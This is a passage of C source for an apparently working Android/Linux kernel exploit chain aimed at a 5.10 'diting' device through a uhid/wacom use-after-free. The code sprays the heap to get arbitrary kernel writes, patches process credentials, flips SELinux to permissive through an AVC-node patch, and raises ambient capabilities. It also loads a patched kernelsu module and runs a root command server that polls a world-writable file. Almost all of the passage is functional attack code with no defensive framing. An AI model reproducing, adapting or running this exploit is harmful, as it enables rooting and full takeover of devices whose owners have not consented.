 * arbitrary kernel address, with no indirect call (so classic CFI never
 * runs).  The pad descriptor maps the touch switch to TOUCHONOFF, so the
 * stored value is 0 and the word is 05 00 0e 00 00 00 00 00.
 *
 * With syn_zero the sw[] state bit is left clear: the switch event is
 * dropped and input_sync()'s EV_SYN/SYN_REPORT appends input_value(0,0,0)
 * instead -- eight clean zero bytes at the same target.
 */
static void build_direct_uaf(unsigned char *buf, size_t len,
                             unsigned long long vals_target, int syn_zero) {
    /* input_event() gates on dev->evbit: the SYN zero store needs EV_SYN
     * (bit0) to be accepted, while the switch-word path stays exactly as
     * before (no SYN store). */
    unsigned long long evbit = syn_zero ? 0x21ULL : 0x20ULL;
    unsigned long long swbit = 1UL << 14;     /* SW_MUTE_DEVICE */
    unsigned long long sw_state = 1UL << 14;  /* state change 1 -> 0 */
    unsigned num_vals = 0;
    unsigned max_vals = 0x1000;               /* no flush */

    memset(buf, 0, len);
    memcpy(buf + DEV_EVBIT, &evbit, 8);
    memcpy(buf + DEV_SWBIT, &swbit, 8);
    /* input_dev+0x1d0 is the inline sw[] state bitmap (measured from
     * input_handle_event: EV_SW loads swbit at +0xc8 and sw at +0x1d0).
     * The TOUCHONOFF pad report carries value 0.  With the state
     * asserted the switch itself is stored (fixed word); with the state
     * left clear the switch is dropped and input_sync's EV_SYN stores
     * eight zero bytes at vals[0] instead.  event@0x1f0 and grab@0x1f8
     * stay 0. */
    if (!syn_zero)
        memcpy(buf + 0x1d0, &sw_state, 8);
    memcpy(buf + DEV_NUM_VALS, &num_vals, 4);
    memcpy(buf + DEV_MAX_VALS, &max_vals, 4);
    memcpy(buf + DEV_VALS, &vals_target, 8);
}

static int direct_uaf_write_ex(unsigned long long target, long spray_n,
                               long spread_ms, int syn_zero) {
    unsigned char *spray_buf = malloc(SPRAY_LEN);
    int fd_t = -1, fd_p = -1;
    int rc = -1;

    if (!spray_buf)
        return -1;
    fd_t = uhid_open();
    fd_p = uhid_open();
    if (fd_t < 0 || fd_p < 0)
        goto out;
    if (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101, rdesc_touch,
                    sizeof(rdesc_touch)) < 0 ||
        uhid_create(fd_p, NAME_PAD, PHYS_COMMON, 0x1102, rdesc_pad,
                    sizeof(rdesc_pad)) < 0)
        goto out;
    {
        long t0 = now_ms();

        pump_until_start(fd_t, t0 + 1500);
        pump_until_start(fd_p, t0 + 1500);
    }
    uhid_destroy(fd_t);
    build_direct_uaf(spray_buf, SPRAY_LEN, target, syn_zero);
    spray_spread(spray_n, spread_ms, spray_buf);
    {
        unsigned char rep[2] = { 0x02, 0x02 }; /* MUTE_DEVICE=1 */

        uhid_input_raw(fd_p, rep, sizeof(rep));
    }
    usleep(150000);
    rc = 0;
out:
    if (fd_p >= 0) {
        uhid_destroy(fd_p);
        close(fd_p);
    }
    if (fd_t >= 0) {
        uhid_destroy(fd_t);
        close(fd_t);
    }
    free(spray_buf);
    return rc;
}

static int direct_uaf_write(unsigned long long target, long spray_n,
                            long spread_ms) {
    return direct_uaf_write_ex(target, spray_n, spread_ms, 0);
}

/* Eight clean zero bytes at `target`: the switch event is dropped (its
 * state bit is left clear) and input_sync stores EV_SYN{0,0,0} at
 * vals[0].  Used to zero cred->fsuid/fsgid (+0x1c) so root-owned files
 * pass the DAC owner check without CAP_DAC_OVERRIDE. */
static int direct_uaf_write_syn(unsigned long long target, long spray_n,
                                long spread_ms) {
    return direct_uaf_write_ex(target, spray_n, spread_ms, 1);
}

/* --- wait-mode child -------------------------------------------------- */

#define CHILD_HELLO 0x9941cce1U

/*
 * The parent leaves /data/local/tmp/ksu.cfg with "inline <slide> <syms>"
 * before releasing the child.  Everything after the credential patch
 * talks through files, so the log is redirected to cve99491.ksu.out.
 * The permissive window was opened by the parent's AVC grant; the loader
 * only has to cover finit_module and then restore Enforcing.
 */
static void ksu_child_stage(void) {
    char cb[256], mode[16] = "", syms[160] = "";
    unsigned long long slide = 0;
    int cf = open("/data/local/tmp/ksu.cfg", O_RDONLY);
    int n, rc;

    if (cf < 0)
        return;
    n = (int)read(cf, cb, sizeof(cb) - 1);
    close(cf);
    unlink("/data/local/tmp/ksu.cfg");
    if (n <= 0)
        return;
    cb[n] = 0;
    if (sscanf(cb, "%15s %llx %159s", mode, &slide, syms) < 2)
        return;
    if (!syms[0])
        snprintf(syms, sizeof syms, "%s",
                 "/data/local/tmp/ko-syms-5.10.246-diting.txt");
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("KSU mode=%s slide=%#llx\n", mode, slide);
    (void)fsync(1);
    rc = ksu_boot_inline(slide, syms);
    printf("KSU_DONE rc=%d\n", rc);
}


/* --- diting temp-root command server -------------------------------- */
#include <stdarg.h>
#include <sys/prctl.h>
#include <sys/syscall.h>

#ifndef SYS_capget
#define SYS_capget 90
#endif
#ifndef SYS_capset
#define SYS_capset 91
#endif

#define RS_CMD    "/data/local/tmp/cve99491.cmd"
#define RS_OUT    "/data/local/tmp/cve99491.cmd.out"
#define RS_STATUS "/data/local/tmp/cve99491.cmd.status"
#define RS_LOG    "/data/local/tmp/cve99491.srv.log"

/* Diagnostics survive the parent's proof-file cleanup. */
static int rs_log_fd = -1;

static void rs_log(const char *fmt, ...) {
    char b[256];
    va_list ap;
    int n;

    if (rs_log_fd < 0)
        return;
    va_start(ap, fmt);
    n = vsnprintf(b, sizeof(b), fmt, ap);
    va_end(ap);
    if (n > 0)
        (void)!write(rs_log_fd, b, (size_t)n);
}

/* run.sh pre-creates the command/proof files world-writable.  Opening an
 * existing file does not need directory write, which this process lacks
 * (fsuid/fsgid 0 fall into the "other" class of a 0771 directory).  Keep the
 * O_CREAT fallback for the standalone `exp rootserver` test. */
static int rs_open_write(const char *path) {
    int f = open(path, O_WRONLY | O_TRUNC);

    if (f < 0)
        f = open(path, O_CREAT | O_WRONLY | O_TRUNC, 0666);
    if (f >= 0)
        (void)fchmod(f, 0666);
    return f;
}

static void rs_clear_cmd(int fd) {
    if (fd >= 0 && ftruncate(fd, 0) == 0)
        return;
    {
        int f = open(RS_CMD, O_WRONLY | O_TRUNC);

        if (f >= 0)
            close(f);
    }
}

/* capget/capset ABI (Linux _LINUX_CAPABILITY_VERSION_3). */
struct rs_cap_hdr {
    uint32_t version;
    int pid;
};

struct rs_cap_data {
    uint32_t effective;
    uint32_t permitted;
    uint32_t inheritable;
};

/* The kernel patches this process's cred to CapEff=CapPrm=
 * 0x0005000e0005000e with CapBnd=0xe.  No exec happens between that patch
 * and the server, so the server keeps the full effective set.  Exec'd
 * commands are limited by the bounding set, so move the bounding-set DAC
 * caps into inheritable and raise them as ambient: ambient survives exec of
 * an unprivileged file.  capset() allows inheritable to grow from the
 * permitted set (no CAP_SETPCAP needed here); ambient raise then only needs
 * permitted + inheritable.  Report exactly what the kernel accepted. */
static void rs_caps_init(void) {
    struct rs_cap_hdr h;
    struct rs_cap_data d[2];
    unsigned long long eff, prm, inh, bnd = 0, amb = 0;
    int err = 0;

    memset(d, 0, sizeof(d));
    h.version = 0x20080522u;    /* _LINUX_CAPABILITY_VERSION_3 */
    h.pid = 0;
    if (syscall(SYS_capget, &h, d) != 0) {
        printf("CAPS_PREP capget errno=%d\n", errno);
        rs_log("caps capget errno=%d\n", errno);
        return;
    }
    eff = ((unsigned long long)d[1].effective << 32) | d[0].effective;
    prm = ((unsigned long long)d[1].permitted << 32) | d[0].permitted;
    inh = ((unsigned long long)d[1].inheritable << 32) | d[0].inheritable;
    {
        int sf = open("/proc/self/status", O_RDONLY);

        if (sf >= 0) {
            char sb[4096];
            int sl = (int)read(sf, sb, sizeof(sb) - 1);

            close(sf);
            if (sl > 0) {
                char *p;

                sb[sl] = 0;
                p = strstr(sb, "CapBnd:");
                if (p)
                    bnd = strtoull(p + 7, NULL, 16);
            }
        }
    }
    inh |= prm & bnd;
    d[0].effective = (uint32_t)eff;
    d[1].effective = (uint32_t)(eff >> 32);
    d[0].permitted = (uint32_t)prm;
    d[1].permitted = (uint32_t)(prm >> 32);
    d[0].inheritable = (uint32_t)inh;
    d[1].inheritable = (uint32_t)(inh >> 32);
    if (syscall(SYS_capset, &h, d) != 0)
        err = errno;
    for (int c = 0; c < 64; c++) {
        if (!((bnd >> c) & 1) || !((prm >> c) & 1))
            continue;
        if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, c, 0, 0) != 0)
            err = errno;
        else
            amb |= 1ULL << c;
    }
    printf("CAPS_PREP eff=%#llx prm=%#llx inh=%#llx bnd=%#llx amb=%#llx "
           "errno=%d\n", eff, prm, inh, bnd, amb, err);
    rs_log("caps eff=%#llx prm=%#llx inh=%#llx bnd=%#llx amb=%#llx "
           "errno=%d\n", eff, prm, inh, bnd, amb, err);
    fflush(stdout);
}

static void rs_proof(const char *tag) {
    char ctx[128] = "?";
    char caps[512] = "";
    int enf = -1;
    int cf = open("/proc/self/attr/current", O_RDONLY);

    if (cf >= 0) {
        int n = (int)read(cf, ctx, sizeof(ctx) - 1);

        close(cf);
        if (n > 0) {
            while (n > 0 && (ctx[n - 1] == '\n' || ctx[n - 1] == 0))
                n--;
            ctx[n] = 0;
        }
    }
    {
        int sf = open("/proc/self/status", O_RDONLY);

        if (sf >= 0) {
            char sb[4096];
            int sl = (int)read(sf, sb, sizeof(sb) - 1);

            close(sf);
            if (sl > 0) {
                static const char *keys[] = {
                    "Uid:", "Gid:", "CapInh:", "CapPrm:", "CapEff:",
                    "CapBnd:", "CapAmb:"
                };
                size_t cl = 0;

                sb[sl] = 0;
                for (size_t k = 0; k < sizeof(keys) / sizeof(keys[0]); k++) {
                    char *p = strstr(sb, keys[k]);
                    if (!p)
                        continue;
                    char *e = strchr(p, '\n');
                    int len = e ? (int)(e - p) : (int)strlen(p);

                    if (cl + (size_t)len + 2 < sizeof(caps)) {
                        memcpy(caps + cl, p, (size_t)len);
                        cl += (size_t)len;
                        caps[cl++] = '\n';
                        caps[cl] = 0;
                    }
                }
            }
        }
    }
    {
        int ef = open("/sys/fs/selinux/enforce", O_RDONLY);

        if (ef >= 0) {
            char b[8] = "";
            int n = (int)read(ef, b, sizeof(b) - 1);

            close(ef);
            if (n > 0)
                enf = atoi(b);
        }
    }
    printf("%s uid=%u euid=%u gid=%u pid=%d enforce=%d\nctx=%s\n%s",
           tag, (unsigned)getuid(), (unsigned)geteuid(), (unsigned)getgid(),
           (int)getpid(), enf, ctx, caps);
    fflush(stdout);
}

static void rs_exec(char *line) {
    char *argv[32];
    int ac = 0;
    char *p = line;

    /* Split in place, honouring single/double quotes so callers can send
     * e.g. grep -E "Cap(Inh|Prm|Eff|Bnd)" /proc/self/status.  No escape
     * processing; a quote only groups (and is removed). */
    while (*p && ac < 31) {
        char *w, *r;
        int q = 0;

        while (*p == ' ' || *p == '\t')
            p++;
        if (!*p)
            break;
        argv[ac++] = p;
        w = p;
        r = p;
        while (*r) {
            if (q) {
                if (*r == q)
                    q = 0;
                else
                    *w++ = *r;
                r++;
            } else if (*r == '\'' || *r == '"') {
                q = (unsigned char)*r++;
            } else if (*r == ' ' || *r == '\t') {
                break;
            } else {
                *w++ = *r++;
            }
        }
        if (*r)
            r++;
        *w = 0;
        p = r;
    }
    argv[ac] = NULL;
    if (!ac)
        return;
    rs_log("exec ac=%d argv0=%s\n", ac, argv[0]);
    printf("SRV exec %s\n", argv[0]);
    {
        /* Clear the previous status in place so the client's wait cannot
         * see a stale rc. */
        int sf0 = rs_open_write(RS_STATUS);

        if (sf0 >= 0)
            close(sf0);
    }
    {
        pid_t pid = fork();

        if (pid == 0) {
            int of = rs_open_write(RS_OUT);
            int oe = errno;

            rs_log("exec child open out rc=%d errno=%d\n", of, oe);
            if (of >= 0) {
                dup2(of, 1);
                dup2(of, 2);
                if (of > 2)
                    close(of);
            }
            {
                int nf = open("/dev/null", O_RDONLY);

                if (nf >= 0) {
                    dup2(nf, 0);
                    if (nf > 2)
                        close(nf);
                }
            }
            for (int i = 3; i < 64; i++)
                close(i);
            execv(argv[0], argv);
            if (errno == ENOENT && !strchr(argv[0], '/')) {
                char pb[256];

                snprintf(pb, sizeof(pb), "/system/bin/%s", argv[0]);
                execv(pb, argv);
            }
            execvp(argv[0], argv);
            rs_log("exec child execv failed argv0=%s errno=%d\n",
                   argv[0], errno);
            _exit(127);
        }
        if (pid > 0) {
            int st = 0;

            waitpid(pid, &st, 0);
            rs_log("exec child pid=%d rc=%#x\n", (int)pid, st);
            printf("SRV exec rc=%#x\n", st);
            {
                int sf = rs_open_write(RS_STATUS);
                int se = errno;

                rs_log("exec open status rc=%d errno=%d\n", sf, se);
                if (sf >= 0) {
                    char b[64];
                    int n = snprintf(b, sizeof b, "rc=%d\n", st);

                    (void)!write(sf, b, (size_t)n);
                    close(sf);
                }
            }
        }
    }
}

static int rootserver_main(void) {
    time_t end;
    int it = 0;
    int last_err = 0;
    int shown_err = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    /* run.sh pre-creates this 0666; the O_CREAT fallback is only for the
     * standalone `exp rootserver` test. */
    rs_log_fd = open(RS_LOG, O_WRONLY | O_APPEND);
    if (rs_log_fd < 0)
        rs_log_fd = open(RS_LOG, O_CREAT | O_WRONLY | O_APPEND, 0666);
    if (rs_log_fd >= 0)
        (void)fchmod(rs_log_fd, 0666);
    rs_log("server start pid=%d uid=%u euid=%u logfd=%d errno=%d\n",
           (int)getpid(), (unsigned)getuid(), (unsigned)geteuid(),
           rs_log_fd, errno);
    printf("SRV start pid=%d uid=%u euid=%u logfd=%d\n", (int)getpid(),
           (unsigned)getuid(), (unsigned)geteuid(), rs_log_fd);
    {
        int df = open("/data/local/tmp", O_RDONLY | O_DIRECTORY);
        int de = errno;

        rs_log("server opendir tmp rc=%d errno=%d\n", df, de);
        if (df >= 0)
            close(df);
    }
    /* Do not unlink: this process has fsuid/fsgid 0, so it falls into the
     * "other" class of the 0771 /data/local/tmp and unlink() needs a
     * directory write (plus a DAC_OVERRIDE capability the shell domain does
     * not grant).  Unlink would also race a command pushed early.  Clear
     * the pre-created files in place instead. */
    {
        int f = rs_open_write(RS_OUT);

        rs_log("server truncate out rc=%d errno=%d\n", f, errno);
        if (f >= 0)
            close(f);
        f = rs_open_write(RS_STATUS);
        rs_log("server truncate status rc=%d errno=%d\n", f, errno);
        if (f >= 0)
            close(f);
        f = rs_open_write(RS_CMD);
        rs_log("server truncate cmd rc=%d errno=%d\n", f, errno);
        if (f >= 0)
            close(f);
    }
    rs_caps_init();
    rs_proof("ROOTSERVER");
    end = time(NULL) + 300;
    while (time(NULL) < end) {
        int cf = open(RS_CMD, O_RDWR);

        if (cf < 0 && errno == EACCES)
            cf = open(RS_CMD, O_RDONLY);
        if (cf >= 0) {
            char line[512];
            ssize_t n = read(cf, line, sizeof(line) - 1);
            int re = errno;

            /* The client truncates and writes in place.  Only act on a
             * complete line so a poll that catches a partial write is
             * retried instead of executing a truncated command. */
            if (n > 0 &&
                (line[n - 1] == '\n' || line[n - 1] == '\r')) {
                line[n] = 0;
                while (n > 0 &&
                       (line[n - 1] == '\n' || line[n - 1] == '\r'))
                    line[--n] = 0;
                rs_log("poll cmd n=%d line=%s\n", (int)n, line);
                printf("SRV cmd %s\n", line);
                rs_clear_cmd(cf);
                close(cf);
                cf = -1;
                if (!strcmp(line, "quit")) {
                    rs_log("server quit\n");
                    break;
                }
                rs_exec(line);
            } else {
                if (n > 0)
                    rs_log("poll partial n=%d\n", (int)n);
                close(cf);
                cf = -1;
            }
            if (cf < 0)
                last_err = 0;
            (void)re;
        } else if (errno != last_err) {
            rs_log("poll open errno=%d it=%d\n", errno, it);
            if (shown_err < 5) {
                printf("SRV poll open errno=%d it=%d\n", errno, it);
                shown_err++;
            }
            last_err = errno;
        }
        if ((++it % 50) == 0)
            rs_log("poll alive it=%d\n", it);
        usleep(100000);
    }
    rs_log("server exit it=%d\n", it);
    printf("SRV exit it=%d\n", it);
    rs_proof("ROOTSERVER_EXIT");
    return 0;
}

/* Final stage of the oracle child: run one diagnostic exec, prove the
 * in-process credential, restore Enforcing and serve root commands in this
 * same task (no exec, so the patched CapEff survives). */
static void child_final_stage(void) {
    {
        int of = open("/data/local/tmp/cve99491.ksu.out",
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (of >= 0) {
            dup2(of, 1);
            dup2(of, 2);
            if (of > 2)
                close(of);
        }
    }
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("CHILD_FINAL pid=%d uid=%u\n", (int)getpid(),
           (unsigned)getuid());
#ifndef DITING_NO_KSU
    ksu_child_stage();
#endif
    /* Diagnostic: fork + exec one system binary with init-owned fds;
     * record the wait status in the proof file. */
    int exec_status = -2;
    {
        pid_t p = fork();
        if (p == 0) {
            int of = open("/data/local/tmp/cve99491.exec.out",
                          O_CREAT | O_WRONLY | O_TRUNC, 0644);
            if (of >= 0) {
                dup2(of, 1);
                dup2(of, 2);
                if (of > 2)
                    close(of);
            }
            int nf = open("/dev/null", O_RDONLY);
            if (nf >= 0) {
                dup2(nf, 0);
                if (nf > 2)
                    close(nf);
            }
            for (int i = 3; i < 64; i++)
                close(i);
            execl("/system/bin/getenforce", "getenforce", (char *)NULL);
            _exit(111);
        }
        if (p > 0) {
            int ws = 0;
            waitpid(p, &ws, 0);
            exec_status = ws;
        }
    }
    /* In-process proof: this task now runs with the patched credential. */
    {
        int pf = open("/data/local/tmp/cve99491.out",
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (pf >= 0) {
            char ctx[128] = "?";
            int cf = open("/proc/self/attr/current", O_RDONLY);
            if (cf >= 0) {
                int n = (int)read(cf, ctx, sizeof(ctx) - 1);
                close(cf);
                if (n > 0) {
                    while (n > 0 && (ctx[n - 1] == '\n' || ctx[n - 1] == 0))
                        n--;
                    ctx[n] = 0;
                }
            }
            char caps[512] = "";
            int sf = open("/proc/self/status", O_RDONLY);
            if (sf >= 0) {
                char sb[4096];
                int sl = (int)read(sf, sb, sizeof(sb) - 1);
                close(sf);
                if (sl > 0) {
                    sb[sl] = 0;
                    static const char *keys[] = {
                        "CapInh:", "CapPrm:", "CapEff:", "CapBnd:"
                    };
                    size_t cl = 0;
                    for (int k = 0; k < 4; k++) {
                        char *p = strstr(sb, keys[k]);
                        if (!p)
                            continue;
                        char *e = strchr(p, '\n');
                        int len = e ? (int)(e - p) : (int)strlen(p);
                        if (cl + (size_t)len + 2 < sizeof(caps)) {
                            memcpy(caps + cl, p, (size_t)len);
                            cl += (size_t)len;
                            caps[cl++] = '\n';
                            caps[cl] = 0;
                        }
                    }
                }
            }
            char out[768];
            int on = snprintf(out, sizeof out,
                              "CHILD uid=%u euid=%u gid=%u pid=%d\n"
                              "ctx=%s\n%s"
                              "exec_status=%#x (0=ran, status<<8 =failed, "
                              "low7=signal)\n",
                              (unsigned)getuid(), (unsigned)geteuid(),
                              (unsigned)getgid(), (int)getpid(), ctx, caps,
                              (unsigned)exec_status);
            (void)!write(pf, out, (size_t)on);
            close(pf);
        }
    }
    /* Hand the shell fds opened by this (ksu) domain: inherited
     * shell-labelled fds would be denied by the fd-use check after the
     * domain move. */
    {
        int of = open("/data/local/tmp/cve99491.sh.out",
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (of >= 0) {
            dup2(of, 1);
            dup2(of, 2);
            if (of > 2)
                close(of);
        }
        int nf = open("/dev/null", O_RDONLY);
        if (nf >= 0) {
            dup2(nf, 0);
            if (nf > 2)
                close(nf);
        }
        for (int i = 3; i < 64; i++)
            close(i);
    }
    /* Restore Enforcing: with KSU disabled the reference's post-finit_module
     * restore never runs.  fsuid is 0 and the AVC node is permissive, so the
     * owner-DAC open and the security:setenforce check stay allowed. */
    {
        int ef = open("/sys/fs/selinux/enforce", O_WRONLY);

        if (ef >= 0) {
            (void)!write(ef, "1", 1);
            close(ef);
        }
    }
    /* Serve root commands from this very process: do not exec.  execl()
     * would recompute the capability sets against cap_bset=0xe and the
     * server would lose CapEff, so call the loop in-process instead.  This
     * task already has euid/fsuid 0 and CapEff=0x0005000e0005000e; its
     * SELinux context and open fds stay valid.  rootserver_main() only
     * returns on quit or the 300 s TTL. */
    rootserver_main();
    _exit(0);
}

static int wait_child_main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    uint32_t hello = CHILD_HELLO;
    (void)!write(4, &hello, sizeof(hello));
    for (;;) {
        char c;
        ssize_t n = read(3, &c, 1);
        uint32_t ids[2];
        if (n <= 0) {
            usleep(10000);
            continue;
        }
        ids[0] = (uint32_t)getuid();
        ids[1] = (uint32_t)getgid();
        if (c == 'X') {
            /* Wait for the flag file the parent creates after the cred
             * patch.  init may open shell_data_file, so the polling keeps
             * working across the SID move. */
            for (int i = 0; i < 1200; i++) {
                int gf = open("/data/local/tmp/go.flag", O_RDONLY);
                if (gf >= 0) {
                    char gb;
                    (void)!read(gf, &gb, 1);
                    close(gf);
                    break;
                }
                usleep(100000);
            }
            child_final_stage();
            _exit(3);
        } else if (c == 'E') {
            /* Userspace side channel for the direct vals path: the
             * caller writes cred+0x10, so euid reports the hit. */
            uint32_t eu = (uint32_t)geteuid();
            (void)!write(4, &eu, sizeof(eu));
        } else if (c == 'C') {
            uint64_t caps[6] = { 0, 0, 0, 0, 0, 0 };
            int sf = open("/proc/self/status", O_RDONLY);
            if (sf >= 0) {
                char sb[4096];
                int sl = (int)read(sf, sb, sizeof(sb) - 1);
                close(sf);
                if (sl > 0) {
                    sb[sl] = 0;
                    char *p = strstr(sb, "CapEff:");
                    if (p)
                        caps[0] = strtoull(p + 7, NULL, 16);
                    p = strstr(sb, "CapBnd:");
                    if (p)
                        caps[1] = strtoull(p + 7, NULL, 16);
                    p = strstr(sb, "CapPrm:");
                    if (p)
                        caps[2] = strtoull(p + 7, NULL, 16);
                    {
                        unsigned a = 0, b = 0, d = 0, e = 0;

                        p = strstr(sb, "\nUid:");
                        if (p && sscanf(p + 1, "Uid:\t%u\t%u\t%u\t%u",
                                        &a, &b, &d, &e) == 4)
                            caps[3] = a;
                        p = strstr(sb, "\nGid:");
                        if (p && sscanf(p + 1, "Gid:\t%u\t%u\t%u\t%u",
                                        &a, &b, &d, &e) == 4) {
                            caps[4] = a;
                            caps[5] = b;
                        }
                    }
                }
            }
            (void)!write(4, caps, sizeof(caps));
        } else if (c == 'B') {
            /* Trigger the setenforce AVC check under the kmem trace and
             * report the avc_node candidates.  The enforce file is opened
             * through its owner DAC bits (fsuid 0); the write is denied
             * until the parent patches the node's flags.
             *
             * A trace window can contain more than the setenforce node:
             * the enforce chr_file open check and the tracefs writes also
             * allocate avc_nodes.  Those are prewarmed outside the window
             * (below), and every remaining candidate is reported with its
             * allocation order.  A node is reported only when the run
             * starts at enforcing=1 and the 0-write was really denied. */
            unsigned long long cand[AVC_MAX_CAND];
            int ncand = 0;
            unsigned char *tb = NULL;
            int cpu = sched_getcpu();
            int open_ok = 0, oerr = 0;
            int efd = -1;
            unsigned fsu = child_fsuid();
            int pre_enf = selinux_enforce_now();
            int post_enf = -1;

            memset(cand, 0, sizeof(cand));
            if (cpu < 0)
                cpu = 0;
            if (pre_enf == 0) {
                int rf = open("/sys/fs/selinux/enforce", O_WRONLY);

                if (rf >= 0) {
                    (void)!write(rf, "1", 1);
                    close(rf);
                }
                pre_enf = selinux_enforce_now();
            }
            if (pre_enf != 1)
                goto b_report;
            /* Outside the trace window: warm the tracefs write decision and
             * the enforce chr_file open decision, so the window contains
             * only the security:setenforce allocation. */
            trace_wr(TR_PATH "/tracing_on", "0");
            efd = open("/sys/fs/selinux/enforce", O_WRONLY);
            if (efd < 0) {
                oerr = errno;
                post_enf = selinux_enforce_now();
                goto b_report;
            }
            open_ok = 1;
            trace_reset();
            trace_wr(TR_PATH "/tracing_on", "1");
            (void)!write(efd, "0", 1);
            close(efd);
            efd = -1;
            trace_wr(TR_PATH "/tracing_on", "0");
            post_enf = selinux_enforce_now();
            tb = malloc(TRACE_BUF_BYTES);
            if (tb) {
                long tn = trace_read_cpu(cpu, tb, TRACE_BUF_BYTES);

                if (tn > 0 && post_enf == 1)
                    ncand = trace_avc_ptrs(tb, (size_t)tn, (int)getpid(),
                                           cand, AVC_MAX_CAND);
                free(tb);
            }
b_report:
            printf("[child] avc trigger pre=%d open=%d errno=%d fsuid=%u "
                   "post=%d candidates=%d", pre_enf, open_ok, oerr, fsu,
                   post_enf, ncand);
            for (int k = 0; k < ncand; k++)
                printf(" %#llx", cand[k]);
            printf("\n");
            {
                struct {
                    uint64_t cand[4];
                    uint32_t ncand;
                    uint32_t open_ok;
                    uint32_t oerr;
                    uint32_t fsuid;
                    uint32_t pre_enf;
                    uint32_t post_enf;
                } rb;
                int rep_n = ncand > 4 ? 4 : ncand;

                memset(&rb, 0, sizeof(rb));
                for (int k = 0; k < rep_n; k++)
                    rb.cand[k] = cand[ncand - rep_n + k];
                rb.ncand = (uint32_t)rep_n;
                rb.open_ok = (uint32_t)open_ok;
                rb.oerr = (uint32_t)oerr;
                rb.fsuid = fsu;
                rb.pre_enf = (uint32_t)pre_enf;
                rb.post_enf = (uint32_t)post_enf;
                (void)!write(4, &rb, sizeof(rb));
            }
        } else if (c == 'R') {
            uint32_t enf = 0xffffffffu;
            int ef = open("/sys/fs/selinux/enforce", O_WRONLY);

            if (ef >= 0) {
                (void)!write(ef, "0", 1);
                close(ef);
            }
            enf = (uint32_t)selinux_enforce_now();
            printf("[child] avc retry enforce=%u\n", enf);
            (void)!write(4, &enf, sizeof(enf));
        } else if (c == 'Q') {
            _exit(0);
        }
    }
}

static int read_full(int fd, void *buf, size_t n) {
    unsigned char *p = buf;
    size_t got = 0;
    while (got < n) {
        ssize_t r = read(fd, p + got, n - got);
        if (r <= 0)
            return -1;
        got += (size_t)r;
    }
    return 0;
}

/*
 * Fork a child that re-execs this binary in wait mode on `cpu`, so its
 * exec allocates a private committed cred we can leak and then patch.
 * Returns the pid; fd 3 (commands) / fd 4 (status) are handed back.
 */

/*
 * Fork a child that re-execs this binary in wait mode on `cpu`, so its
 * exec allocates a private committed cred we can leak and then patch.
 * Returns the pid; fd 3 (commands) / fd 4 (status) are handed back.
 */
static pid_t spawn_wait_child(int cpu, int *go_out, int *st_out) {
    int go[2], st[2];
    if (pipe(go) || pipe(st))
        return -1;
    pid_t p = fork();
    if (p == 0) {
        char ch;
        int g2, s2;
        cpu_set_t set;
        close(go[1]);
        close(st[0]);
        CPU_ZERO(&set);
        CPU_SET(cpu, &set);
        sched_setaffinity(0, sizeof(set), &set);
        g2 = fcntl(go[0], F_DUPFD, 20);
        s2 = fcntl(st[1], F_DUPFD, 20);
        if (g2 < 0 || s2 < 0)
            _exit(125);
        close(go[0]);
        close(st[1]);
        dup2(g2, 3);
        close(g2);
        dup2(s2, 4);
        close(s2);
        if (read(3, &ch, 1) != 1)
            _exit(126);
        execl("/proc/self/exe", "exp", "wait", (char *)NULL);
        _exit(127);
    }
    if (p < 0) {
        close(go[0]);
        close(go[1]);
        close(st[0]);
        close(st[1]);
        return -1;
    }
    close(go[0]);
    close(st[1]);
    *go_out = go[1];
    *st_out = st[0];
    return p;
}

static void usage(const char *p) {
    fprintf(stderr,
        "usage: %s [--spray N] [--spread N MS] [--cpu N] [--syms PATH]\n"
        "  Runs the full EXP chain: wacom OOB KASLR leak, kmem-trace cred\n"
        "  discovery, direct vals[] credential patch, AVC-setenforce grant,\n"
        "  patched kernelsu.ko load, ksud install and GRANT_ROOT.\n"
        "  Needs /data/local/tmp/ksu-a12.ko and the 5.10.246 symbol table\n"
        "  (default /data/local/tmp/ko-syms-5.10.246-diting.txt, --syms overrides).\n",
        p);
}

int main(int argc, char **argv) {
    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main();

    /* diting: leak-only stage (validates the ToolSerial OOB + evdev read
     * before any kernel write). */
    if (argc > 1 && !strcmp(argv[1], "rootserver"))
        return rootserver_main();
    if (argc > 1 && !strcmp(argv[1], "leak")) {
        int lcpu = 0;
        unsigned llo = 0, lhi = 0;
        int lok = 0;

        for (int i = 2; i < argc; i++)
            if (!strcmp(argv[i], "--cpu") && i + 1 < argc)
                lcpu = atoi(argv[++i]);
        {
            cpu_set_t set;

            CPU_ZERO(&set);
            CPU_SET(lcpu, &set);
            (void)sched_setaffinity(0, sizeof(set), &set);
        }
        for (int a = 0; a < 4 && !lok; a++) {
            if (a)
                usleep(200000);
            if (leak_word(2288, &llo) == 0 && leak_word(2289, &lhi) == 0)
                lok = 1;
        }
        if (!lok) {
            fprintf(stderr, "[-] KASLR leak failed\n");
            return 1;
        }
        {
            unsigned long long worker = ((unsigned long long)lhi << 32) | llo;
            unsigned long long slide = worker - SYM_UHID_WORKER;

            printf("[+] worker.func = %#llx  slide = %#llx\n", worker, slide);
            /* KASLR slide is 2 MiB aligned, so the low 12 bits of the
             * leaked cfi_jt must still match the link-time address. */
            return ((worker >> 48) == 0xffff &&
                    (worker & 0xfff) == (SYM_UHID_WORKER & 0xfff)) ? 0 : 1;
        }
    }
    /* diting: tracefs trigger smoke test. */
    if (argc > 1 && !strcmp(argv[1], "trace")) {
        int rc = trace_prepare();

        printf("trace_prepare=%d\n", rc);
        return rc ? 1 : 0;
    }

    setvbuf(stdout, NULL, _IONBF, 0);

    long spray_n = 4096, spread_ms = 300;
    int cpu = 0;
    const char *syms = "/data/local/tmp/ko-syms-5.10.246-diting.txt";

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--spray") && i + 1 < argc)
            spray_n = atol(argv[++i]);
        else if (!strcmp(argv[i], "--spread") && i + 2 < argc) {
            spray_n = atol(argv[++i]);
            spread_ms = atol(argv[++i]);
        } else if (!strcmp(argv[i], "--cpu") && i + 1 < argc)
            cpu = atoi(argv[++i]);
